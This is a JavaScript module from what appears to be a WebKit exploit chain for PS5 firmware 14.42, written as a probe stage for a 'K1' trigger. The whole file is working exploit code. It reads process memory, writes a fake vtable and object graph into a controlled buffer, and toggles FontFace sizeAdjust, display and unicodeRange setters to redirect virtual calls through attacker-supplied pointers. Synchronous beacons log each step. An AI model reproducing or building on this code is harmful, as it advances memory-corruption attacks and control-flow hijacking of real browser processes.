// Probe v9 diagnostics for the K1 trigger (PS5 14.42). Loaded after
// k1-locate-v7.js and before k1-test-v8.js. This file makes no libc call.
// - k1_attr_probe(face): FontFace.sizeAdjust exposure and setter parse check.
// - k1_sync_mark(tag, data): synchronous XHR beacon to /beacon/<tag>. It
//   returns before the next native call, so the host log keeps the mark if
//   that call kills the WebProcess (sendBeacon can be dropped on a crash).
// - k1_diag_make(env): build reachTest and relayTest for the live CF+0x58 graph.
//   reachTest(kind, tag): swap the fake client vtable for a stage copy whose
//     slots are all the empty stub (vt - 0x31971c8 = slot2/slot5 of the real
//     client vtable), except slot4 (fontPropertyChanged) and slot6 (ref),
//     which are the real CSSFontFaceSet::ref (slot6 of the real client
//     vtable). ref(rdi=client) increments the client m_refCount at
//     graph+0x28: 0x100 -> 0x101 (ref only) or 0x102 (ref and slot4). A hit
//     proves iterateClients used the fake client; hit = c28 !== 0x100.
//   relayTest(kind, tag): real fake client vtable and packed graph (observer
//     m_callback preset = callable - 1; the WeakPtr built in forEach refs the
//     WeakPtrImpl and adds 1, so m_callback = callable). The callable is
//     [0]=apTable (fr_function_ap - 0x8180), [8]=fakeArg, [0x10]=real
//     CSSFontFaceSet::ref. A hit calls ref(fakeArg) and increments the stage
//     word at fakeArg+0x10 from 0x21 to 0x22 (ok=1): observer relay and
//     callable table work without any libc call.
// Triggers: sizeAdjust ('110%'/'111%'), display ('block'/'swap'), unicodeRange
// ('U+0-10FFFF'/'U+1-10FFFE'); each setter calls fontPropertyChanged(face).
const K1_DISPLAY_VALUES = ['block', 'swap'];
const K1_UR_VALUES = ['U+0-10FFFF', 'U+1-10FFFE'];
const K1_FAKE_ARG_OFF = 0x400;
const K1_FAKE_ARG_INIT = 0x21;
let k1_display_toggle = 0;
let k1_ur_toggle = 0;

function k1_fire_attr(kind) {
  if (kind === 'sa') {
    k1_adjust_toggle ^= 1;
    k1_target_face.sizeAdjust = K1_SIZE_ADJUST[k1_adjust_toggle];
  } else if (kind === 'display') {
    k1_display_toggle ^= 1;
    k1_target_face.display = K1_DISPLAY_VALUES[k1_display_toggle];
  } else {
    k1_ur_toggle ^= 1;
    k1_target_face.unicodeRange = K1_UR_VALUES[k1_ur_toggle];
  }
}

function k1_err_text(e) {
  return String((e && e.name) || e) + ':' + String((e && e.message) || '').slice(0, 60);
}

function k1_sync_mark(tag, data) {
  try {
    const x = new XMLHttpRequest();
    x.open('POST', '/beacon/' + tag, false);
    x.setRequestHeader('Content-Type', 'text/plain');
    x.send(String(data));
  } catch (e) {}
}

function k1_attr_probe(face) {
  const hasSA = 'sizeAdjust' in face ? 1 : 0;
  let saThrow = 'none';
  try {
    face.sizeAdjust = 'zzz';
    saThrow = 'no-throw';
  } catch (e) {
    saThrow = String((e && e.name) || e).slice(0, 40);
  }
  let saBack = '';
  try {
    saBack = String(face.sizeAdjust);
  } catch (e) {
    saBack = 'ERR';
  }
  if (saThrow === 'no-throw') {
    try {
      delete face.sizeAdjust;
    } catch (e) {}
  }
  fr_log(
    'MEASURE-K1-ATTR',
    'hasSA=' + hasSA +
      '|throw=' + saThrow +
      '|back=' + saBack +
      '|hasDisplay=' + ('display' in face ? 1 : 0) +
      '|hasUR=' + ('unicodeRange' in face ? 1 : 0),
  );
  return hasSA;
}

function k1_diag_make(env) {
  const stageView = env.stageView;
  const stageRaw = env.stageRaw;
  const backing = env.backing;
  const callable = env.callable;
  const apTable = env.apTable;
  const cf = env.cf;
  const vt = env.vt;
  const g = K1_STAGE_GRAPH;
  // Empty vtable stub: slot2/slot5 of the picked client vtable are this stub.
  const stub = vt - 0x31971c8;
  if (!fr_is_module_like(stub)) throw new Error('K1_RET_STUB');
  fr_log('MEASURE-K1-VT-PRE', 'addr=' + hex64(fr_fake_client_vt) + '|cycles=' + fr_stage);
  const fvtRaw = fr_read_memory(fr_fake_client_vt, 0x40, 'K1-PROBE-VT-RAW');
  const fSlots = [];
  for (let i = 0; i < 8; i++) fSlots.push(rd_u64(fvtRaw, i * 8));
  const clientRef = fSlots[6];
  if (!fr_is_module_like(clientRef)) throw new Error('K1_CLIENT_REF');
  fr_log(
    'MEASURE-K1-VT',
    'stub=' + offhex(stub - vt) +
      '|s4=' + offhex(fSlots[4] - vt) +
      '|s6=' + offhex(clientRef - vt) +
      '|s7=' + offhex(fSlots[7] - vt) +
      '|cycles=' + fr_stage,
  );
  // Fake client vtable copy in the stage (graph + 0x500).
  const probeVtAddr = backing + g + 0x500;
  const fakeArgAddr = backing + g + K1_FAKE_ARG_OFF;
  const writeProbeVt = () => {
    for (let i = 0; i < 8; i++) k1_w64(stageView, g + 0x500 + i * 8, stub);
    k1_w64(stageView, g + 0x500 + 0x20, clientRef); // slot4 fontPropertyChanged
    k1_w64(stageView, g + 0x500 + 0x30, clientRef); // slot6 ref
  };
  const reachTest = (kind, tag) => {
    writeProbeVt();
    k1_pack_graph(stageView, backing, cf + 0xa0, callable);
    k1_w64(stageView, g + 0x18, probeVtAddr);
    k1_sync_mark('K1-SYNC-REACH', 'kind=' + kind + '|cycles=' + fr_stage);
    let err = 'ok';
    try {
      k1_fire_attr(kind);
    } catch (e) {
      err = k1_err_text(e);
    }
    const c28 = stageView.getUint32(g + 0x28, true);
    const hit = c28 !== 0x100 ? 1 : 0;
    fr_log(tag, 'kind=' + kind + '|c28=0x' + hex32(c28) + '|hit=' + hit + '|err=' + err + '|cycles=' + fr_stage);
    return hit;
  };
  const relayTest = (kind, tag) => {
    for (let i = 0; i < 0x40; i++) stageRaw[g + K1_FAKE_ARG_OFF + i] = 0;
    stageView.setUint32(g + K1_FAKE_ARG_OFF + 0x10, K1_FAKE_ARG_INIT, true);
    k1_pack_graph(stageView, backing, cf + 0xa0, callable);
    k1_w64(stageView, K1_STAGE_K, apTable);
    k1_w64(stageView, K1_STAGE_K + 8, fakeArgAddr);
    k1_w64(stageView, K1_STAGE_K + 16, clientRef);
    k1_sync_mark('K1-SYNC-RELAY', 'kind=' + kind + '|cycles=' + fr_stage);
    let err = 'ok';
    try {
      k1_fire_attr(kind);
    } catch (e) {
      err = k1_err_text(e);
    }
    const c10 = stageView.getUint32(g + K1_FAKE_ARG_OFF + 0x10, true);
    const ok = c10 === K1_FAKE_ARG_INIT + 1 ? 1 : 0;
    fr_log(tag, 'kind=' + kind + '|arg10=0x' + hex32(c10) + '|ok=' + ok + '|err=' + err + '|cycles=' + fr_stage);
    return ok;
  };
  return { reachTest, relayTest };
}
